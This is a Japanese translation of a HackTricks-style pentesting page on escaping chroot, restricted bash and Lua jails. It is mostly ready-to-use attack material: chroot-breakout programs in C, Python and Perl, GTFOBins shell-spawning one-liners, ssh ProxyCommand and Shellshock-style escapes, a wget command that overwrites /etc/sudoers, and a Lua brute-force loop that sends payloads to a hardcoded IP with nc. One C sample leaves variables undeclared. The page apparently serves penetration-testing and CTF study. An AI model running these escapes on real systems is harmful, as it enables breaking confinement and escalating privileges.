# <span class="translation-source-anchor" id="escaping-from-jails"></span>Jailからの脱出

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**「Shell」プロパティを持つバイナリを実行できるか** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **検索する**

## <span class="translation-source-anchor" id="chroot-escapes"></span>chrootからの脱出

[Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations)より：chrootの仕組みは、**特権を持つ**（**root**）**ユーザー**による意図的な改ざんを**防ぐことを目的としていません**。ほとんどのシステムでは、chroot環境は適切に入れ子にならず、十分な権限を持つchroot内のプログラムは、**2回目のchrootを実行して外部へ脱出できる場合があります**。\
通常、脱出するにはchroot内でrootである必要があります。<sup>[[4]](#references)</sup>

> [!TIP]
> 次のような状況を悪用し、`chroot`から脱出するために、[**chw00t**](https://github.com/earthquake/chw00t)という**ツール**が作成されました。<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>root権限 + カレント作業ディレクトリ

> [!WARNING]
> chroot内で**root**であれば、**別のchrootを作成**することで**脱出できます**。これは（Linuxでは）2つのchrootを共存させられないためです。フォルダーを作成し、その新しいフォルダーに**新たなchrootを作成**して、そのときに**その外側にいる**と、今度は**新しいchrootの外側**にいることになり、したがってファイルシステム内にいることになります。
>
> 通常、chrootは作業ディレクトリを指定した場所に移動しないため、chrootを作成してもその外側にいることができます。<sup>[[4]](#references)[[5]](#references)</sup>

通常、chroot jail内に`chroot`バイナリは見つかりませんが、バイナリを**コンパイルしてアップロードし、実行する**ことはできます。:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + 保存済みFD

> [!WARNING]
> これは前のケースと似ていますが、この場合は**攻撃者が現在のディレクトリへのファイル記述子を保存し**、その後**新しいフォルダーにchrootを作成します**。最後に、chrootの**外側**からその**FD**に**アクセス**できるため、それを使って**脱出します**。<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS（Unixドメインソケット）

> [!WARNING]
> FDはUnixドメインソケット経由で渡せるため、次のようにします。:
>
> - 子プロセスを作成する（fork）
> - 親プロセスと子プロセスが通信できるようにUDSを作成する
> - 別のディレクトリで子プロセス内のchrootを実行する
> - 親プロセスで、新しい子プロセスのchroot外にあるディレクトリのFDを作成する
> - UDSを使って、そのFDを子プロセスに渡す
> - 子プロセスでそのFDにchdirする。chrootの外にあるため、chroot jailから脱出できる。<sup>[[5]](#references)[[6]](#references)</sup>

### root + mount

> [!WARNING]
>
> - ルートデバイス（/）をchroot内のディレクトリにマウントする
> - そのディレクトリにchrootする
>
> これはLinuxで可能です。<sup>[[5]](#references)</sup>

### root + /proc

> [!WARNING]
>
> - まだマウントされていない場合は、procfsをchroot内のディレクトリにマウントする
> - /proc/1/rootのように、rootまたはcwdのエントリが異なるPIDを探す
> - そのエントリにchrootする。<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>root（?）+ fork

> [!WARNING]
>
> - 子プロセスを作成し、ファイルシステム内のより深い別のディレクトリにchrootして、そこへ移動する
> - 親プロセスから、子プロセスがいるディレクトリを、子プロセスのchrootより前の階層にあるディレクトリへ移動する
> - この子プロセスはchrootの外にいることになる。<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - プロセスが`ptrace`でアタッチできるかどうかは、認証情報、ケイパビリティ、およびYamaなどの有効なセキュリティモジュールによって決まります。そのため、同じユーザーによるデバッグもシステムポリシーで制限される場合があります。<sup>[[8]](#references)</sup>
> - アタッチが許可されていれば、プロセスにptraceでアタッチし、その内部でシェルコードを実行できます（[この例を参照](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)）。<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash jail

### <span class="translation-source-anchor" id="enumeration"></span>列挙

jailに関する情報を取得する:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>PATHを変更する

PATH環境変数を変更できるか確認する。<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>vimを使う

Vimが使える場合は、`shell`オプションを実行可能なシェルに設定し、`:shell`を実行します。<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>ページャーとヘルプビューアー

制限された環境でも、**ページャー**や**ヘルプビューアー**が使えることはよくあります。通常、`PATH`を再構築しようとするより、これらを悪用するほうが手早く済みます。

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

`git`が使える場合、その`--paginate`オプションは出力を`less`または`$PAGER`に渡します。ページャーから脱出できる場合に便利です。<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>よく使われるGTFOBinsのワンライナー

アクセス可能なバイナリがわかったら、まずは定番のシェル起動方法を試します。

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

許可されたコマンドを自由に実行するのではなく、コマンドに**引数を注入**することしかできない場合は、**GTFOArgs**も確認してください。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>スクリプトを作成

内容が _/bin/bash_ の実行可能ファイルを作成できるか確認します

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>SSH経由でBashを取得

SSHで接続している場合、制限されたログインシェルの代わりに**別のプログラム**を実行するようサーバーに要求できることがよくあります。<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

`ssh`がローカルで許可されている数少ないバイナリの1つであれば、**GTFOBin**としても悪用できることを覚えておきましょう。`LocalCommand`および`ProxyCommand`オプションは、ローカルで設定された補助コマンドを実行します。<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>宣言

Bashでは、namerefを使うと代入先が別の変数に切り替わります。また、`BASH_CMDS`に要素を追加すると、そのコマンドがBash内部のコマンドハッシュテーブルに登録されます。<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wgetの`-O`オプションは、ダウンロードした内容を指定した出力ファイルに書き込みます。そのパスへの書き込みが可能なら、`/etc/sudoers`などのファイルを上書きできます。<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>制限付きシェルのラッパー（`git-shell`、`rssh`、`lshell`）

環境によっては、通常の`rbash`ではなく、`git-shell`、`rssh`、`lshell`などの**ラッパー**が起動します。

- `git-shell`で受け付けられるのは、サーバー側のGitコマンドと`~/git-shell-commands/`内にあるものだけです。このディレクトリが存在する場合は、`help`を実行して、許可されているカスタムアクションを一覧表示します。そこへの**書き込み**が可能なら、そのディレクトリに配置した実行可能ファイルはすべて実行できるようになります。<sup>[[3]](#references)</sup>
- `rssh` / `lshell`では通常、`scp`、`sftp`、`rsync`、またはGit形式の操作のみが許可されています。その場合は、まず**ファイル書き込みの手段**に注目します。書き込み可能な場所に`authorized_keys`、シェルの起動ファイル、または補助スクリプトをアップロードし、その後`ssh -t ...`で再接続します。
- ラッパーがコマンドラインをフィルタリングするだけの場合は、アクセス可能なバイナリを列挙してから、**GTFOBins / GTFOArgs**に立ち返ります。

### <span class="translation-source-anchor" id="other-tricks"></span>その他のテクニック

こちらも参照してください：

- [**Fireshell Security - 制限付きLinuxシェルのエスケープ手法**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - 制限付きLinuxシェルからのエスケープ**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**次のページも参考になるかもしれません：**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python Jail

Python Jailからの脱出方法については、次のページをご覧ください：


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua Jail

このページでは、Lua内で使用できるグローバル関数を確認できます：[https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base)。<sup>[[16]](#references)</sup>

標準の`load`、`string.char`、`os.execute`関数が利用できる場合、これらを使ってこのチャンクを構築して実行できます。<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

ドット構文の代わりに`rawget`を使って、テーブル内の関数を取得することもできます。<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

`pairs`を使うと、ライブラリテーブルを列挙できます。<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

`pairs`がテーブルのインデックスを列挙する順序は未定義なので、特定の関数が最初に現れることを前提にしないでください。特定の関数を実行する必要がある場合は、異なるLua環境を読み込み、ライブラリの最初の関数を呼び出す総当たり攻撃を実行できます。<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**対話型Luaシェルを取得する**：制限付きのLuaシェル内にいる場合、`debug.debug()`を呼び出すと対話モードに入り、新しい（そしてできれば制限のない）Luaシェルを取得できます。<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Chw00t：さまざまなchroot環境から脱出する方法（Bucsay Balazs、DeepSecでの講演とスライド）](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [GNU Bashリファレンスマニュアル – 制限付きシェル](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – chroot脱出ツール](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Linuxマニュアルページ](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Linuxマニュアルページ](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Vimドキュメント](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Bash 組み込みコマンド – GNU Bash リファレンスマニュアル](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Bash 変数 – GNU Bash リファレンスマニュアル](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [GNU Wget マニュアル](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – OpenBSD マニュアルページ](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – OpenBSD マニュアルページ](https://man.openbsd.org/ssh_config)
- [16] [Lua 5.4 リファレンスマニュアル](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs：引数インジェクション攻撃ベクトル一覧](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
